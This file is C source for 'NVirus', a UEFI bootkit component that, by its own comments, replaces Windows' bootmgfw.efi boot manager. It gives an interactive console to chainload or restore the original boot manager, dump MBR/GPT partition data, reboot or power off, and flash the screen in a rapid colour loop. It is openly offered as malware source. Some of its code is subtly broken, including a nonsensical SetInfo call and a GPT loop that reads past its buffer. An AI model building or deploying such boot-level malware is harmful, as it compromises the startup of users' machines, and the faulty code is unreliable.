// NVirus UEFI CLI - hijacks \EFI\Microsoft\Boot\bootmgfw.efi, keeps a backup.
#include <efi.h>
#include <efilib.h>

#define BAKDIR  L"\\EFI\\NVirus"
#define BAK     L"\\EFI\\NVirus\\bootmgfw.bak"
#define TARGET  L"\\EFI\\Microsoft\\Boot\\bootmgfw.efi"
#define FALLBK  L"\\EFI\\Boot\\BOOTX64.EFI"

static EFI_FILE_HANDLE Root = NULL;

static void P(CHAR16* s) { ST->ConOut->OutputString(ST->ConOut, s); }
static void NL(void)     { P(L"\r\n"); }

static EFI_STATUS OpenRoot(void)
{
    EFI_LOADED_IMAGE* li; EFI_SIMPLE_FILE_SYSTEM_PROTOCOL* fs; EFI_STATUS s;
    s = BS->HandleProtocol(ImageHandle, &LoadedImageProtocol, (void**)&li);
    if (EFI_ERROR(s)) return s;
    s = BS->HandleProtocol(li->DeviceHandle, &FileSystemProtocol, (void**)&fs);
    if (EFI_ERROR(s)) return s;
    return fs->OpenVolume(fs, &Root);
}

static EFI_STATUS CopyFile(CHAR16* src, CHAR16* dst)
{
    EFI_FILE_HANDLE a, b; EFI_STATUS s; UINT8 buf[8192]; UINTN n, w;
    EFI_FILE_INFO* fi; UINT8 fib[512]; UINTN fis = sizeof fib;

    s = Root->Open(Root, &a, src, EFI_FILE_MODE_READ, 0);
    if (EFI_ERROR(s)) return s;
    s = Root->Open(Root, &b, dst,
                   EFI_FILE_MODE_READ|EFI_FILE_MODE_WRITE|EFI_FILE_MODE_CREATE, 0);
    if (EFI_ERROR(s)) { a->Close(a); return s; }

    fi = (EFI_FILE_INFO*)fib;
    fi->Size = 0;
    b->SetInfo(b, &FileSystemInfoId ? fi : fi, fis);
    fi->Size = 0;
    b->SetInfo(b, fi, fis);

    for (;;) {
        n = sizeof buf;
        s = a->Read(a, &n, buf);
        if (EFI_ERROR(s) || n == 0) break;
        w = n;
        s = b->Write(b, &w, buf);
        if (EFI_ERROR(s)) break;
    }
    b->Close(b); a->Close(a);
    return EFI_SUCCESS;
}

static EFI_INPUT_KEY GetKey(void)
{
    EFI_INPUT_KEY k; UINTN i;
    for (;;) {
        BS->WaitForEvent(1, &ST->ConIn->WaitForKey, &i);
        if (!EFI_ERROR(ST->ConIn->ReadKeyStroke(ST->ConIn, &k)) && k.ScanCode == 0)
            return k;
    }
}

static void ReadLine(CHAR16* buf, UINTN cap)
{
    UINTN len = 0; EFI_INPUT_KEY k; CHAR16 t[2];
    for (;;) {
        k = GetKey();
        if (k.UnicodeChar == CHAR_CARRIAGE_RETURN) break;
        if (k.UnicodeChar == CHAR_BACKSPACE && len) {
            len--; P(L"\b \b"); continue;
        }
        if (k.UnicodeChar < 0x20 || len >= cap - 1) continue;
        buf[len++] = k.UnicodeChar;
        t[0] = k.UnicodeChar; t[1] = 0; P(t);
    }
    buf[len] = 0; NL();
}

static void Cls(void)
{
    ST->ConOut->SetAttribute(ST->ConOut, EFI_LIGHTGRAY|EFI_BACKGROUND_BLACK);
    ST->ConOut->ClearScreen(ST->ConOut);
}

static void Eyes(void)
{
    UINT8 a = 0x1E;
    P(L"Flashing. Any key to stop.\r\n");
    for (;;) {
        ST->ConOut->SetAttribute(ST->ConOut, a);
        ST->ConOut->ClearScreen(ST->ConOut);
        ST->ConOut->SetCursorPosition(ST->ConOut, 24, 11);
        P(L"  (o) (o)   N V I R U S   (o) (o)  ");
        a += 2; if (a > 0x7F) a = 0x1E;
        BS->Stall(33000);
        EFI_INPUT_KEY k;
        if (!EFI_ERROR(ST->ConIn->ReadKeyStroke(ST->ConIn, &k))) {
            ST->ConIn->Reset(ST->ConIn, FALSE);
            Cls(); return;
        }
    }
}

static void Part(void)
{
    EFI_BLOCK_IO* bio; EFI_DISK_IO* dio; EFI_LOADED_IMAGE* li;
    UINT8 hdr[512], ent[128]; UINTN i;
    Print(L"LBA0 (PMBR): ");
    if (EFI_ERROR(BS->HandleProtocol(ImageHandle, &LoadedImageProtocol, (void**)&li))) return;
    if (EFI_ERROR(BS->HandleProtocol(li->DeviceHandle, &DiskIoProtocol, (void**)&dio))) {
        P(L"no disk io\r\n"); return;
    }
    BS->HandleProtocol(li->DeviceHandle, &BlockIoProtocol, (void**)&bio);
    dio->ReadDisk(dio, bio->Media->MediaId, 0, 512, hdr);
    for (i = 0x1BE; i < 0x1FE; i += 16)
        Print(L"type %02x start %-8x size %-8x\r\n",
              hdr[i+4],
              *(UINT32*)(hdr+i+8),
              *(UINT32*)(hdr+i+12));
    if (CompareMem(hdr + 0x1BE + 4, "\xEE", 1)) { P(L"no GPT\r\n"); return; }
    dio->ReadDisk(dio, bio->Media->MediaId, 512, 512, hdr);
    if (CompareMem(hdr, "EFI PART", 8)) { P(L"bad GPT header\r\n"); return; }
    Print(L"GPT entry LBA %ld count %d\r\n",
          *(UINT64*)(hdr+72), *(UINT32*)(hdr+80));
    dio->ReadDisk(dio, bio->Media->MediaId, *(UINT64*)(hdr+72) * 512, 128, ent);
    for (i = 0; i < 128; i++)
        Print(L"%02d %g\r\n", i, (GUID*)(ent + i*128));
}

static void Boot(void)
{
    EFI_DEVICE_PATH* dp; EFI_HANDLE h; CHAR16* args = NULL;
    P(L"Chainloading backup bootmgfw...\r\n");
    dp = FileDevicePath(NULL, BAK);
    if (!dp) { P(L"no path\r\n"); return; }
    if (EFI_ERROR(BS->LoadImage(FALSE, ImageHandle, dp, NULL, 0, &h))) {
        P(L"LoadImage failed\r\n"); return;
    }
    BS->StartImage(h, NULL, &args);
}

int efi_main(EFI_HANDLE ih, EFI_SYSTEM_TABLE* st)
{
    CHAR16 line[128], up[128]; UINTN i;
    ImageHandle = ih; ST = st; BS = st->BootServices; RT = st->RuntimeServices;

    InitializeLib(ih, st);
    if (EFI_ERROR(OpenRoot())) { P(L"no ESP\r\n"); return 1; }
    ST->ConIn->Reset(ST->ConIn, FALSE);
    Cls();
    P(L"NVirus UEFI CLI  v1.0\r\n");
    P(L"bootmgfw.efi hijacked. BOOT chains Windows, RESTORE puts it back.\r\n\r\n");

    for (;;) {
        P(L"NV> ");
        ReadLine(line, 128);
        for (i = 0; line[i]; i++) up[i] = (CHAR16)CharToUpper(line[i]);
        up[i] = 0;

        if (!StrCmp(up, L"HELP")) {
            P(L"HELP CLS VER TIME PART EYES BOOT RESTORE REBOOT OFF\r\n");
        } else if (!StrCmp(up, L"CLS")) {
            Cls();
        } else if (!StrCmp(up, L"VER")) {
            P(L"NVirus 1.0 - GDI/MBR/GPT payload\r\n");
        } else if (!StrCmp(up, L"TIME")) {
            EFI_TIME t; RT->GetTime(&t, NULL);
            Print(L"%04d-%02d-%02d %02d:%02d:%02d UTC\r\n",
                  t.Year, t.Month, t.Day, t.Hour, t.Minute, t.Second);
        } else if (!StrCmp(up, L"PART")) {
            Part();
        } else if (!StrCmp(up, L"EYES")) {
            Eyes();
        } else if (!StrCmp(up, L"BOOT")) {
            Boot();
        } else if (!StrCmp(up, L"RESTORE")) {
            if (EFI_ERROR(CopyFile(BAK, TARGET))) P(L"restore failed\r\n");
            else P(L"bootmgfw.efi restored\r\n");
        } else if (!StrCmp(up, L"REBOOT")) {
            RT->ResetSystem(EfiResetCold, EFI_SUCCESS, 0, NULL);
        } else if (!StrCmp(up, L"OFF")) {
            RT->ResetSystem(EfiResetShutdown, EFI_SUCCESS, 0, NULL);
        } else if (up[0]) {
            P(L"Unknown command.\r\n");
        }
    }
}